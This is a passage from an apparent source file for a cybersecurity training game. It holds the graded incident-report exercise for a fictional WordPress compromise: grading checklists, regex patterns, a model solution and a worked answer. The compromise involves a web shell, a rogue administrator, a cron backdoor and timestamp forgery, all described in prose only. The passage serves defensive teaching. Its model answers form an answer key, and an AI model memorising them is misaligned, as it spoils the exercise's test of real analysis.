      debrief: "Each ID points at a different control: patching and a WAF rule for T1190, a no-PHP-in-uploads rule and file integrity monitoring for T1505.003, an alert on new administrators for T1136, ctime-based monitoring for T1070.006, and a check on non-system crontabs for T1053.003.",
    },
    {
      kind: "report", id: "finding", xp: 45,
      prompt: "The finding for RocketStack's incident channel. Short sentences; every claim from the evidence you read.",
      slots: [
        {
          id: "what", label: "What happened", maxWords: 60, placeholder: "Verdict, how they got in, how far they got",
          checks: [
            { label: "States the verdict (true positive)", anyOf: ["true positive"] },
            { label: "Names the plugin (Starboard Forms)", anyOf: ["starboard"] },
            { label: "Says a web shell was planted", anyOf: ["web shell", "webshell", "img-cache"] },
          ],
          forbidden: [
            { pattern: "re:(?<!not a )\\bfalse positive\\b", say: "A 201 for a .php upload, twelve commands, a new administrator and a modified theme: nothing supports a false positive." },
            { pattern: "re:\\bj\\.alvarez\\b[^.]{0,40}\\b(compromised|attacker|malicious|rogue)\\b", say: "j.alvarez logged in from the office at 08:31 to edit a post. Nothing ties her account to the attack." },
          ],
        },
        {
          id: "timeline", label: "Timeline (UTC)", maxWords: 70, placeholder: "The key moments, with times",
          checks: [
            { label: "Gives the exploit time (02:41)", anyOf: ["02:41"] },
            { label: "Names the rogue administrator (stack-support)", anyOf: ["stack-support"] },
            { label: "Names the injected file (footer.php)", anyOf: ["footer.php"] },
          ],
        },
        {
          id: "persistence", label: "What they left behind", maxWords: 60, placeholder: "Every way back in",
          checks: [
            { label: "Names the cron backdoor", anyOf: ["crontab", "cron"] },
            { label: "Names the rogue administrator", anyOf: ["stack-support"] },
            { label: "Names the shell file", anyOf: ["img-cache", "web shell", "webshell"] },
          ],
        },
        {
          id: "evidence", label: "Evidence (cite the sources)", maxWords: 60, placeholder: "Which source proves which part",
          checks: [
            { label: "Cites the nginx access log", anyOf: ["access.log", "access log"] },
            { label: "Cites the PHP-FPM or nginx error log", anyOf: ["php8.1-fpm", "fpm", "error.log", "error log"] },
            { label: "Cites the database or WP-CLI", anyOf: ["wp user", "wp-cli", "wp_users", "usermeta", "session_tokens", "dump"] },
            { label: "Cites the file times (stat or ctime)", anyOf: ["stat", "ctime", "change time"] },
          ],
        },
        {
          id: "cleanup", label: "Cleanup, in order", maxWords: 90, placeholder: "Contain first, then remove, then fix the cause",
          checks: [
            { label: "Removes the crontab before the shell", anyOf: ["re:cron[^.]{0,120}(then|before|first)[^.]{0,80}(shell|img-cache|php)", "re:(first|1\\.|1\\))[^.]{0,40}cron"] },
            { label: "Deletes the rogue administrator and its sessions", anyOf: ["stack-support"] },
            { label: "Restores footer.php", anyOf: ["footer.php"] },
            { label: "Updates the plugin (2.4.2) or removes it", anyOf: ["2.4.2", "update starboard", "remove starboard", "deactivate starboard", "re:(update|upgrade|patch|remove|deactivate)[^.]{0,30}(plugin|starboard)"] },
            { label: "Rotates the database password and keys read from wp-config.php", anyOf: ["rotate", "wp-config", "database password", "db password", "salts"] },
            { label: "Stops PHP running from uploads", anyOf: ["re:(deny|block|disable|stop|prevent)[^.]{0,40}(php|execution)[^.]{0,40}uploads", "re:uploads[^.]{0,40}(deny|no php|noexec|disable php|block php)"] },
          ],
        },
      ],
      solution: {
        slots: {
          what: "True positive: an unauthenticated upload bug in Starboard Forms 2.4.1 let an attacker plant a web shell on rs-mkt-web01, create a WordPress administrator, inject a redirect into the theme and add a cron backdoor.",
          timeline: "02:41:54 upload of img-cache-5c1e.php (201) from 198.51.100.77; 02:52 to 03:29 twelve commands from 203.0.113.140; 03:04:37 stack-support created; 03:12:58 its login; 03:19:46 footer.php saved; 03:27:12 touch -r on footer.php; 03:29:40 www-data crontab.",
          persistence: "The www-data crontab that re-downloads the shell every 15 minutes, the img-cache-5c1e.php web shell, and the stack-support administrator with a live session.",
          evidence: "nginx access.log (route, shell POSTs, query strings, logins, theme editor), php8.1-fpm.log and error.log, wp user list and session_tokens from the dump, stat showing footer.php's ctime 03:27:12.",
          cleanup: "First remove the www-data crontab, then delete the img-cache shell, then delete stack-support and its sessions, restore footer.php from the deploy, update Starboard Forms to 2.4.2, rotate the database password and wp-config salts, deny PHP under uploads in nginx and set DISALLOW_FILE_EDIT.",
        },
      },
      hint: "One slot, one job. The checklist looks for the facts and the order, not for length.",
      where: "Everything is in your earlier answers: the plugin, the shell and its addresses, the commands, the account, the footer and its ctime, the crontab. For the cleanup, think about what puts things back if you remove them in the wrong order.",
      worked: "What: True positive: Starboard Forms 2.4.1's upload route let an attacker plant a web shell and take over the site.\nTimeline: 02:41:54 upload (201); 03:04:37 stack-support created; 03:12:58 login; 03:19:46 footer.php saved; 03:27:12 touch -r; 03:29:40 crontab.\nPersistence: www-data crontab re-downloading the img-cache shell every 15 minutes; the stack-support administrator.\nEvidence: access.log, php8.1-fpm.log, wp user list and session_tokens, stat (ctime).\nCleanup: first remove the crontab, then the shell; delete stack-support; restore footer.php; update to 2.4.2; rotate the DB password and salts; deny PHP in uploads.",
      debrief: "The root causes are three settings, each of which alone would have broken the chain: an unpatched plugin with an update waiting since Saturday, nginx willing to run PHP from the uploads folder, and the theme file editor left enabled (DISALLOW_FILE_EDIT false), which turned an administrator login into code on every page. A finding that names all three gives the web team something to fix, not just something to clean.",
    },
  ],
};

export const PLUGIN_NIGHT_MISSIONS = { m1: PLUGIN_NIGHT_M1, m2: PLUGIN_NIGHT_M2, m3: PLUGIN_NIGHT_M3, m4: PLUGIN_NIGHT_M4 };
